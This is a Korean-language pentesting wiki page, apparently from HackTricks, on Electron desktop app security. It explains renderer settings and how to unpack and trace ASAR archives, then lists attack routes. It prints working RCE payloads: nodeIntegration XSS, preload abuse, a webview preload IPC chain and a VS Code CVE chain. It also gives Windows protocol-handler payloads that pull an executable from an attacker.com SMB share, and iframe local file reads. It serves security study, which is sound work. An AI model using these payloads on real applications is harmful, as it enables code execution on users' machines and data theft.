# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Electron 데스크톱 앱

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>소개

Electron은 권한이 높은 **Node.js** 메인 프로세스와 **Chromium** 렌더러 프로세스를 결합합니다. Electron은 웹 브라우저가 아닙니다. 애플리케이션 코드가 파일 시스템 및 셸 접근과 같은 기능을 의도적으로 노출할 수 있으므로, 신뢰할 수 없는 콘텐츠를 로드할 때는 일반 웹사이트보다 더욱 엄격하게 경계를 설계해야 합니다.<sup>[[21]](#references)</sup>

Electron 애플리케이션 코드는 일반적으로 `.asar` 아카이브에 패키징됩니다. 소스 코드를 검토하기 전에 압축을 해제하세요:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

애플리케이션의 `package.json`은 메인 진입점을 지정합니다. 이 파일은 일반적으로 렌더러 창을 만들고 보안에 민감한 `webPreferences`를 설정합니다.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron에는 두 가지 주요 프로세스 유형이 있습니다:

- 메인 프로세스(NodeJS에 완전히 접근 가능)
- 렌더러 프로세스(보안상의 이유로 NodeJS 접근을 제한해야 함)

![Electron 데스크톱 앱 - 소개: 렌더러 프로세스(보안상의 이유로 NodeJS 접근을 제한해야 함)](<../../images/image (182).png>)

**렌더러 프로세스**는 파일을 로드하는 브라우저 창입니다:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**메인 프로세스**는 각 렌더러 프로세스를 구성하며, 보통 `BrowserWindow`를 만들 때 설정합니다. 보안 설정은 렌더러가 침해되더라도 네이티브 코드 실행으로 이어질 가능성을 줄여 주지만, 신뢰할 수 없는 콘텐츠 자체를 안전하게 만들지는 않습니다.<sup>[[21]](#references)[[22]](#references)</sup>

최소한 다음 렌더러 환경설정을 검토하세요:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** 은 기본값이 `false`입니다. 이를 활성화하면 렌더러 JavaScript가 Node.js API에 접근할 수 있으며, 해당 렌더러의 샌드박스도 비활성화됩니다.
- **`contextIsolation`** 은 기본값이 `true`입니다. 페이지의 JavaScript 컨텍스트를 preload 스크립트 및 Electron 내부에서 사용하는 컨텍스트와 분리합니다.
- **`preload`** 에는 기본 경로가 없습니다. 경로를 지정하면 preload 스크립트가 페이지 스크립트보다 먼저 실행되며, `contextBridge`를 통해 범위가 제한된 API를 노출할 수 있습니다.
- Electron 20부터 **`sandbox`** 의 기본값은 `true`입니다. 이 설정은 렌더러의 운영 체제 리소스 접근을 제한합니다. `nodeIntegration: true`로 설정하면 샌드박스가 비활성화됩니다.
- **`nodeIntegrationInWorker`** 의 기본값은 `false`이며, Web Worker에서 Node.js 통합을 제어합니다.
- **`nodeIntegrationInSubFrames`** 의 기본값은 `false`입니다.
  - **`nodeIntegration`** 이 **활성화**되면 Electron 애플리케이션 내에서 **iframe으로 로드된** 웹 페이지에서 **Node.js API**를 사용할 수 있습니다.
  - **`nodeIntegration`** 이 **비활성화**된 경우에도 preload 스크립트는 iframe에서 로드됩니다.

구성 예:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

[여기](https://7as.es/electron/nodeIntegration_rce.txt)에 있는 몇 가지 **RCE 페이로드** :<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>임베디드 미리보기의 팝업 처리

Electron 앱이 스크립트 실행이 가능한 HTML을 삽입하고 미리보기에서만 `window.open`을 패치하면, 새로 생성된 자식 프레임에는 수정되지 않은 팝업 API가 계속 노출될 수 있습니다. 보고된 ChatGPT Classic 클라이언트에서는 이 호출로 사용자 제스처 없이 팝업이 열렸습니다. 이는 해당 클라이언트에만 해당하는 문제였으며, 이후 미리보기가 수정되었습니다. 샌드박스의 전제 조건과 예시는 [자식 프레임 팝업 기법](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper)을 참조하세요. 샌드박스 사전 요구 사항과 예제를 확인하세요.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>트래픽 캡처

start-main 구성을 수정하고 다음과 같은 프록시 사용을 추가합니다:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>REA를 사용한 정적 ASAR-네이티브 경계 추적

**REA**는 JavaScript 부트스트랩을 실행하지 않고 ASAR 또는 추출된 애플리케이션 디렉터리를 읽을 수 있습니다. 애플리케이션 그래프에는 패키지 진입점, 번들 모듈, `BrowserWindow` 및 preload 설정, `contextBridge` 멤버, IPC 등록, 네이티브 애드온 요청, 소스 맵 식별자가 기록됩니다. 이를 시작점으로 삼아 렌더러에 노출된 기능이 권한이 있는 메인 프로세스 핸들러로 이어지는 경로를 추적할 수 있습니다.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

문자열 리터럴로 된 기능을 대상으로 하려면 전체 Evidence 레코드를 `application`으로 전달하고, 시드 값을 대상에서 관찰된 값으로 바꾸세요:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

같은 `trace_application_feature` 워크플로에서는 관찰된 문자열 리터럴 API 멤버, IPC 채널 또는 모듈도 시드로 사용할 수 있습니다. 반환된 소스 위치를 기준으로 결과 핸들러 경로, 검증 후보 및 네이티브 핸드오프를 확인하세요. 렌더러의 `invoke`는 동일한 정확한 문자열 리터럴 채널을 사용하는 유일한 `ipcMain.handle`/`handleOnce` 후보와만 짝을 이룹니다. `send`도 마찬가지로 유일한 `ipcMain.on`/`once`/`addListener` 후보가 있어야 합니다. 동적 핸들러나 중복 핸들러는 확인되지 않은 상태로 남습니다. 요청된 `.node` 멤버는 검증된 네이티브 내보내기가 아닙니다. 이 결론을 내리려면 Hopper/Ghidra Evidence의 아티팩트 다이제스트가 일치해야 합니다. 정적 도달 가능성만으로 해당 경로가 실행되었음을 입증할 수도 없습니다.<sup>[[24]](#references)[[25]](#references)</sup>

렌더러에서 메인 프로세스로 이어지는 신뢰 경계와 핸들러 검증에 대해서는 [IPC를 통한 Electron contextIsolation RCE](electron-contextisolation-rce-via-ipc.md)를 참조하세요.

공급자에 바인딩된 네이티브 후속 분석에 대해서는 [리버싱 도구 및 기본 기법](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea)을 참조하세요.

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Electron 자동 업데이트 공격 표면

릴리스 피드 무결성, 롤백, 서명된 채널 혼동, 스테이징 파일 TOCTOU에 대해서는 [Electron 자동 업데이트 신뢰 경계](electron-auto-update-trust-boundaries.md)를 참조하세요.

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron 로컬 코드 삽입

설치된 앱에 대한 로컬 쓰기 또는 계측 접근 권한이 있다면, ASAR/메인 프로세스 및 V8 스냅샷 경로와 OS별 링크에 대해서는 [Electron 로컬 코드 삽입 및 스냅샷 변조](electron-local-code-injection-and-snapshot-tampering.md)를 참조하세요.

## <span class="translation-source-anchor" id="rce-xss--nodeintegration"></span>원격 코드 실행(RCE): XSS + nodeIntegration

**nodeIntegration**이 **on**으로 설정되어 있으면 웹 페이지의 JavaScript에서 `require()`를 호출하는 것만으로 Node.js 기능을 쉽게 사용할 수 있습니다. 예를 들어 Windows에서 calc 애플리케이션을 실행하는 방법은 다음과 같습니다:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="rce-preload"></span>RCE: 사전 로드

이 설정에 지정된 스크립트는 **렌더러의 다른 스크립트보다 먼저 로드**되므로 **Node API에 제한 없이 액세스**할 수 있습니다:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

따라서 이 스크립트는 페이지에 노드 기능을 내보낼 수 있습니다:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **`contextIsolation`이 활성화되어 있으면 작동하지 않습니다**

## <span class="translation-source-anchor" id="rce-xss--contextisolation"></span>원격 코드 실행: 교차 사이트 스크립팅 + 컨텍스트 격리

_**contextIsolation**_ 은 **웹 페이지 스크립트와 Electron 내부 코드의 JavaScript 사이에 분리된 컨텍스트**를 만들어 각 코드의 JavaScript 실행이 서로에게 영향을 주지 않도록 합니다. 이는 RCE 가능성을 제거하는 데 필요한 기능입니다.

컨텍스트가 격리되어 있지 않으면 공격자는 다음을 수행할 수 있습니다:

1. **렌더러에서 임의의 JavaScript 실행** (XSS 또는 외부 사이트로 이동)
2. preload 또는 Electron 내부 코드에서 사용하는 **내장 메서드를 자신의 함수로 덮어쓰기**
3. **덮어쓴 함수**의 사용을 **유도**
4. RCE?

내장 메서드를 덮어쓸 수 있는 곳은 두 군데입니다. preload 코드 또는 Electron 내부 코드입니다:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>클릭 이벤트 우회

링크를 클릭할 때 제한이 적용된다면, 일반적인 왼쪽 클릭 대신 **가운데 클릭을 하면** 우회할 수 있습니다.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>shell.openExternal을 통한 RCE

이 예시에 대한 자세한 내용은 [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) 및 [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Electron 데스크톱 애플리케이션을 배포할 때는 `nodeIntegration` 및 `contextIsolation`의 올바른 설정이 중요합니다. 이러한 설정을 적용하면 메인 프로세스에서 preload 스크립트 또는 Electron 네이티브 코드를 대상으로 하는 **클라이언트 측 원격 코드 실행(RCE)** 이 효과적으로 방지된다는 점은 이미 확립되어 있습니다.

사용자가 링크를 클릭하거나 새 창을 열면 애플리케이션의 보안과 기능에 중요한 특정 이벤트 리스너가 트리거됩니다:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

이러한 리스너는 자체 **비즈니스 로직**을 구현하기 위해 **데스크톱 애플리케이션에서 재정의됩니다** . 애플리케이션은 이동하려는 링크를 내부에서 열지, 외부 웹 브라우저에서 열지 판단합니다. 이 판단은 일반적으로 `openInternally` 함수로 수행됩니다. 이 함수가 `false`를 반환하면 `shell.openExternal` 함수를 사용해 링크를 외부에서 열어야 한다는 의미입니다.

**간략한 의사 코드는 다음과 같습니다:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Electron JS 보안 모범 사례에서는 신뢰할 수 없는 콘텐츠를 `openExternal` 함수에 전달하지 말 것을 권고합니다. 다양한 프로토콜을 통해 RCE가 발생할 수 있기 때문입니다. 운영 체제는 RCE를 유발할 수 있는 다양한 프로토콜을 지원합니다. 이 주제에 대한 자세한 예시와 추가 설명은 [이 자료](https://positive.security/blog/url-open-rce#windows-10-19042)를 참고할 수 있으며, 여기에는 이 취약점을 악용할 수 있는 Windows 프로토콜 예시가 포함되어 있습니다.<sup>[[10]](#references)</sup>

macOS에서는 `openExternal` 함수를 악용해 `shell.openExternal('file:///System/Applications/Calculator.app')`에서처럼 임의의 명령을 실행할 수 있습니다.

**Windows 프로토콜 악용 예시:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + 취약한 preload IPC + shell.openExternal

이 취약점은 **[이 보고서](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)** 에서 확인할 수 있습니다.<sup>[[11]](#references)</sup>

**webviewTag**는 **사용이 중단된 기능**으로, **NodeJS**를 **렌더러 프로세스**에서 사용할 수 있게 합니다. 이 기능을 사용하면 다음과 같이 preload 컨텍스트 내부에 스크립트를 로드할 수 있으므로 비활성화해야 합니다:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

따라서 임의의 페이지를 로드하는 데 성공한 공격자는 해당 태그를 사용해 **임의의 preload 스크립트를 로드**할 수 있습니다.

그런 다음 이 preload 스크립트는 **취약한 IPC 서비스(`skype-new-window`)** 를 호출하는 데 악용되었습니다. 해당 서비스는 RCE를 일으키기 위해 **`shell.openExternal`** 을 호출했습니다:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>내부 파일 읽기: XSS + contextIsolation

**`contextIsolation`을 비활성화하면 `<webview>` 태그를 사용할 수 있어**, `<iframe>`와 마찬가지로 로컬 파일을 읽고 외부로 유출할 수 있습니다. 제공된 예시에서는 이 취약점을 악용해 내부 파일의 내용을 읽는 방법을 보여 줍니다:<sup>[[2]](#references)</sup>

![RCE: webviewTag + 취약한 preload IPC + shell.openExternal - 내부 파일 읽기: XSS + contextIsolation: contextIsolation을 비활성화하면 ...에 사용되는 태그를 사용할 수 있습니다.](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

또한 **내부 파일을 읽는** 다른 방법도 소개하며, Electron 데스크톱 앱의 심각한 로컬 파일 읽기 취약점을 강조합니다. 여기에는 애플리케이션을 악용하고 데이터를 외부로 유출하기 위해 스크립트를 삽입하는 방법이 포함됩니다:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + 구버전 Chromium**

애플리케이션에 번들로 포함된 **Chromium** 버전이 오래되었고 알려진 취약점이 있다면 이를 악용해 XSS를 RCE로 이어지게 할 수 있습니다.<sup>[[20]](#references)</sup>\
이 **분석 글**에서 예시를 확인할 수 있습니다: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**내부 URL 정규식 우회로 XSS 피싱하기**

XSS를 발견했지만 **RCE를 유발하거나 내부 파일을 탈취할 수 없는** 경우에도 **피싱으로 자격 증명을 탈취**할 수 있습니다.<sup>[[1]](#references)</sup>

먼저 프런트엔드 코드를 살펴 새 URL이 열릴 때 어떤 일이 일어나는지 확인합니다:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

**`openInternally`** 호출은 플랫폼 링크를 **데스크톱 창**에서 열지, 타사 리소스를 시스템 브라우저에서 열지 결정합니다.

함수의 URL 허용 목록 정규식을 우회할 수 있다면—예를 들어 호스트 이름의 마침표를 이스케이프하지 않은 경우—공격자는 XSS를 악용해 공격자가 제어하는 인프라에 그럴듯한 자격 증명 입력 창을 띄울 수 있습니다:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://` 프로토콜

[Electron 보안 가이드](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols)에서 언급했듯이, **`file://`** 에서 실행되는 페이지에는 광범위한 파일 접근 권한이 부여됩니다. 따라서 **XSS를 이용해 사용자 시스템에서 임의의 파일을 불러올 수 있습니다** . 올바르게 설계된 **사용자 지정 프로토콜**은 특정 파일 집합에 대한 액세스를 제한할 수 있습니다.<sup>[[21]](#references)</sup>

데스크톱 어시스턴트 미리보기에서 별도의 작업자 컨텍스트 파일 범위 우회를 알아보려면 [AI 어시스턴트 임베디드 브라우저의 신뢰 경계](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope)를 참조하세요.

## <span class="translation-source-anchor" id="remote-module"></span>Remote 모듈

Electron Remote 모듈을 사용하면 **렌더러 프로세스가 메인 프로세스 API에 액세스할 수 있어** Electron 애플리케이션 내 통신이 용이해집니다. 하지만 이 모듈을 활성화하면 심각한 보안 위험이 발생합니다. 애플리케이션의 공격 표면이 넓어져 교차 사이트 스크립팅(XSS) 공격과 같은 취약점에 더 쉽게 노출됩니다.

> [!TIP]
>  **remote** 모듈은 메인 프로세스의 일부 API를 렌더러 프로세스에 노출하지만, 구성 요소만 악용해 RCE를 얻기는 쉽지 않습니다. 그러나 구성 요소가 민감한 정보를 노출할 수 있습니다.

> [!WARNING]
>  여전히 remote 모듈을 사용하는 많은 앱은 렌더러 프로세스에서 **NodeIntegration을 활성화해야 하는** 방식으로 사용하며, 이는 **매우 큰 보안 위험**입니다.

Electron에 내장된 `remote` 모듈은 더 이상 사용되지 않도록 지정된 후 제거되었습니다. 여전히 해당 모델이 필요한 애플리케이션은 별도의 `@electron/remote` 패키지를 사용할 수 있습니다. 보안 및 성능에 미치는 영향을 고려해 신뢰할 수 없는 렌더러에 remote 스타일 기능을 노출하지 마세요.

`@electron/remote`은 먼저 **메인 프로세스에서 초기화해야** 합니다:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

그런 다음 렌더러 프로세스에서 모듈의 객체를 가져올 수 있습니다:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[블로그 게시물](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** 에서는 remote 모듈의 객체 **`app`** 이 노출하는 흥미로운 **함수** 몇 가지를 소개합니다:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - 현재 인스턴스를 **종료**하고 새 인스턴스를 **실행**하여 애플리케이션을 **다시 시작**합니다. **앱 업데이트** 또는 중요한 **상태 변경**에 유용합니다.
- **`app.setAppLogsPath([path])`**  
   - **앱 로그**를 저장할 디렉터리를 **정의**하거나 **만듭니다** . **`app.getPath()`** 또는 **`app.setPath(pathName, newPath)`** 를 사용해 로그를 **가져오거나** **수정할** 수 있습니다.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - 현재 실행 파일을 지정된 **프로토콜**의 **기본 처리기**로 **등록**합니다. 필요한 경우 **사용자 지정 경로**와 **인수**를 지정할 수 있습니다.
- **`app.setUserTasks(tasks)`**  
   - **점프 목록** (Windows)의 **작업 범주**에 작업을 **추가**합니다. 각 작업은 앱의 **실행** 방식이나 전달할 **인수**를 제어할 수 있습니다.
- **`app.importCertificate(options, callback)`**  
   - **PKCS#12 인증서**를 시스템의 **인증서 저장소**로 **가져옵니다** (Linux 전용). 결과를 처리하는 데 **콜백**을 사용할 수 있습니다.
- **`app.moveToApplicationsFolder([options])`**  
   - 애플리케이션을 **응용 프로그램 폴더**로 **이동**합니다(macOS). Mac 사용자를 위한 **표준 설치**를 보장하는 데 도움이 됩니다.
- **`app.setJumpList(categories)`**  
   - **Windows**에서 **사용자 지정 점프 목록**을 **설정**하거나 **제거**합니다. 사용자에게 작업이 표시되는 방식을 구성하려면 **카테고리**를 지정할 수 있습니다.
- **`app.setLoginItemSettings(settings)`**  
   - **로그인** 시 실행할 **실행 파일**과 해당 **옵션**을 **구성합니다** (macOS 및 Windows만 해당).
  
Example:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>systemPreferences 모듈

Electron에서 시스템 환경설정에 접근하고 **시스템 이벤트를 발생시키는** **주요 API**입니다. **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault**, **setUserDefault**와 같은 메서드는 모두 이 모듈에 **포함됩니다** .

**사용 예:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### <span class="translation-source-anchor" id="subscribenotification--subscribeworkspacenotification"></span>**알림 구독 / 워크스페이스 알림 구독**

* NSDistributedNotificationCenter를 사용해 **macOS 네이티브 알림**을 **수신합니다** .  
* **macOS Catalina** 이전에는 CFNotificationCenterAddObserver에 **nil**을 전달해 분산 알림 **전체**를 감지할 수 있었습니다.  
* **Catalina / Big Sur** 이후에도 샌드박스 앱은 여전히 **다양한 이벤트**를 **구독**할 수 있습니다 (예: **화면 잠금/잠금 해제**, **볼륨 마운트**, **네트워크 활동** 등)를 이름으로 알림을 등록해 **이름으로**.

### <span class="translation-source-anchor" id="getuserdefault--setuserdefault"></span>**사용자 기본값 가져오기 / 사용자 기본값 설정**

* macOS에서 **애플리케이션** 또는 **전역** 환경설정을 저장하는 **NSUserDefaults**와 **인터페이스합니다** .
    
* **getUserDefault**는 **최근 파일 위치**나 **사용자의 지리적 위치**와 같은 민감한 정보를 **가져올** 수 있습니다.
    
* **setUserDefault**는 이러한 환경설정을 **변경**하여 앱의 **구성**에 영향을 줄 수 있습니다.
    
* **이전 Electron 버전** (v8.3.0 이전)에서는 NSUserDefaults의 **표준 스위트**만 **접근할 수 있었습니다**.

## Shell.showItemInFolder

이 함수는 지정된 파일을 파일 관리자에서 표시합니다. 영향을 받는 플랫폼과 버전에서는 이 동작으로 **파일이 자동으로 실행될 수 있었습니다**.

자세한 내용은 [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>를 확인하세요.

## <span class="translation-source-anchor" id="content-security-policy"></span>콘텐츠 보안 정책

Electron 앱에는 **XSS 공격을 방지**하기 위한 **콘텐츠 보안 정책(Content Security Policy, CSP)** 이 있어야 합니다. **CSP**는 브라우저에서 **신뢰할 수 없는 코드**의 **실행**을 **방지하는** 데 도움이 되는 **보안 표준**입니다.

일반적으로 **`main.js`** 파일이나 **`index.html`** 템플릿의 **meta 태그**에 CSP를 넣어 **구성**합니다.

자세한 내용은 다음을 확인하세요:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: Webview CSP + postMessage 신뢰 + 로컬 파일 로딩(VS Code 1.63)

이 실제 공격 체인은 Visual Studio Code 1.63(CVE-2021-43908)에 영향을 미쳤으며, 웹뷰의 단일 마크다운 기반 XSS가 CSP, postMessage, 스킴 핸들러의 잘못된 설정으로 어떻게 전체 RCE로 이어질 수 있는지 보여 줍니다. 공개 PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

공격 체인 개요
- 웹뷰 CSP를 통한 첫 번째 XSS: 생성된 CSP에 `style-src 'self' 'unsafe-inline'`이 포함되어 있어 `vscode-webview://` 컨텍스트에서 인라인/스타일 기반 인젝션이 가능했습니다. 페이로드는 `/stealID`로 비콘을 보내 대상 웹뷰의 extensionId를 유출했습니다.
- 대상 웹뷰 URL 구성: 유출된 ID를 사용해 `vscode-webview://<extensionId>/.../<publicUrl>`을 구성합니다.
- postMessage 신뢰 문제를 통한 두 번째 XSS: 바깥쪽 웹뷰는 엄격한 출처/유형 검사 없이 `window.postMessage`를 신뢰하고 `allowScripts: true`로 공격자 HTML을 로드했습니다.
- 스킴/경로 재작성을 통한 로컬 파일 로드: 페이로드는 `file:///...`을 `vscode-file://vscode-app/...`으로 다시 쓰고 `exploit.md`를 `RCE.html`로 바꿔, 취약한 경로 검증을 악용해 권한이 높은 로컬 리소스를 로드했습니다.
- Node가 활성화된 컨텍스트에서의 RCE: 로드된 HTML은 Node API를 사용할 수 있는 상태로 실행되어 OS 명령 실행으로 이어졌습니다.

최종 컨텍스트의 RCE 프리미티브 예시
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

postMessage 신뢰 문제 관련 자료:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: 합성 웹뷰 단축키 + 선언적 확장 명령 브리지

웹뷰 신뢰 경계 탈출이 아니라 VS Code 확장 설치 및 `activate()` 실행에 관한 내용은 [VS Code 확장 드롭 셰어 실행](../vscode-extension-abuse.md)을 참고하세요.

2026년 6월에는 다른 유형의 VS Code 웹뷰 탈출이 나타났습니다. 웹뷰 프리로드가 `keydown` 데이터를 호스트 워크벤치로 전달하고 호스트가 이를 실제 사용자 입력으로 처리했기 때문에, **노트북/미리보기 웹뷰 안의 신뢰할 수 없는 JavaScript가 권한 있는 전역 단축키를 합성할 수 있었습니다.** <sup>[[14]](#references)</sup>

이는 프로젝트가 제어하는 콘텐츠가 권한이 높은 편집기 기능에 도달하는 IDE 신뢰 경계 공격의 더 광범위한 역사에 속합니다.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>경계 실패

교차 출처/샌드박스 웹뷰가 공격자 제어 키보드 필드(`key`, `code`, `keyCode`, 수정자 키, `repeat`)를 권한이 높은 `postMessage`/메시지 포트 브리지에 **`event.isTrusted`를 확인하지 않고** 복사하면, 웹뷰 내부의 JavaScript가 다음을 이용해 워크벤치 단축키를 실행할 수 있습니다.<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

이는 브라우저에서 **합성 타이핑이 차단되는** 경우에 특히 유용합니다. 스크립트로 만든 키 이벤트는 일반적으로 HTML `<input>` 요소에 임의의 텍스트를 **입력할 수 없지만**, `keydown`을 직접 처리하는 단축키는 여전히 실행합니다.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>실제 악용 패턴

